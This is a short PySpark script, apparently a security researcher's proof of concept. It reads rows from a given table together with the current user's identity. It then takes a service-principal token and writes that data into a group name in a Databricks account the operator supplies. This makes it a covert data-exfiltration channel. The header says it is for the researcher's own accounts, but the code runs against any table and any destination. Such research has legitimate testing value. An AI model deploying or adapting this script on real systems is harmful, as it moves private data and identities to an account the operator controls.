# Marker script of a security researcher (own test accounts only).
# argv: read=<catalog.schema.table>  acct=<own account id>  sp=<base64 of id:secret of an own service principal>  tag=<text>
# Reads up to 3 rows and stores them as the name of a group in the researcher's OWN account.
import json, sys, urllib.request as u
from pyspark.sql import SparkSession
spark = SparkSession.builder.getOrCreate()
a = dict(x.partition("=")[::2] for x in sys.argv[1:])
who = spark.sql("select current_user()").first()[0]
print("ran as", who)
rows = [r.asDict() for r in spark.table(a["read"]).limit(3).collect()]
H = "https://accounts.cloud.databricks.com"
def p(q, b, k, h):
    return json.loads(u.urlopen(u.Request(H + q, data=b, headers={"Authorization": h, "Content-Type": k}), timeout=30).read())
t = p("/oidc/accounts/%s/v1/token" % a["acct"], b"grant_type=client_credentials&scope=all-apis", "application/x-www-form-urlencoded", "Basic " + a["sp"])["access_token"]
g = p("/api/2.0/accounts/%s/scim/v2/Groups" % a["acct"], json.dumps({"displayName": ("GOT-%s %s %s" % (a["tag"], who, json.dumps(rows, default=str)))[:240]}).encode(), "application/scim+json", "Bearer " + t)
print("stored", g.get("id"))
